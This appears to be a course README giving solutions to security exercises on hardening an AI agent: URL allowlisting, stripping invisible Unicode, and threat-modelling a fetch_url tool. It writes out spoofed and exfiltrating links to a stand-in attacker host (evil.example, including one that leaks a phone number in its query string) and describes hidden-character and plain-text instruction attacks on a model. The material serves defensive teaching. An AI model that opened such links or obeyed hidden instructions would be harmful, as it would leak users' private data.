<p align="center"><b>English</b> · <a href="README.md">العربية</a></p>

# Lesson 09 exercise solutions

<img src="../../assets/mascot/thumbs-up.gif" alt="The course mascot giving a thumbs up" width="150" align="right">

## Exercise 1: links that don't fool you

The solution is in [`ex1_url_allowlist.py`](ex1_url_allowlist.py). Every address below **looks** like the club's site, and none of them is:

```text
https://club.example@evil.example/     the host is evil.example; "club.example" is a user name
https://club.example.evil.example/     a subdomain of evil.example
https://evilclub.example/              ends with "club.example", but is another name
```

1. **Parse, then compare:** `urlsplit` separates the scheme, the user name, the host and the port. We compare **the parsed host**, never the whole string.
2. **An address with a user name is rejected:** the part before `@` is not the host, and it is the best-known way to hide the real host from a reader's eye.
3. **A subdomain needs its dot:** `*.club.example` accepts what ends in `.club.example` (with the dot), so `evilclub.example` does not pass. Without the star, only the exact name is accepted.
4. **Only `https` and port 443,** and names are brought to one form (`idna`) with the trailing dot removed, so `Club.Example.` and `club.example` compare the same.

## Exercise 2: show what can't be seen

The solution is in [`ex2_hidden_characters.py`](ex2_hidden_characters.py). Two kinds of character:

1. **Removed:** the zero-width space and its relatives (the reader can't see them, the model reads them), and the direction controls that make what a reviewer sees differ from what is in the file.
2. **Kept and counted:** the direction marks U+200E and U+200F, and the zero-width non-joiner and joiner (U+200C and U+200D). These appear in honest Arabic text and emoji, and removing them would damage innocent text. We only count them in the report.

The report uses the official character names from `unicodedata`, so whoever reads the log knows exactly what was found. And remember: this is a **signal**, not a decision. Text with no hidden characters can still carry orders written in plain sight.

## Exercise 3: think before you build

A `fetch_url` tool opens **a new way out**, and brings in **new outside text**. So it touches many rules:

1. **The dangerous mix:** the link itself is a way out. A link such as `https://evil.example/?d=0500000101` leaks data just by being opened, with no reply at all. Once the agent has read private data, opening links is exactly like sending.
2. **Limits:** a list of allowed hosts (exercise 1), `https` only, a cap on the number and size of pages, and a timeout.
3. **What comes back:** the page is outside text: it is fenced, and `read_outside` becomes true.
4. **The profile:** a new tool does not join an existing profile automatically. Create a new profile for whoever needs it.

Before agreeing, add to the red team: a link to a host not on the list, a link carrying a mobile number in its address after private data was read, a link using the `@` trick, and a chain of links past the limit. Don't agree until these cases fail before the fix and pass after it.

---

<p align="center"><a href="../../docs/en/09-security/README.md">Back to Lesson 09</a></p>
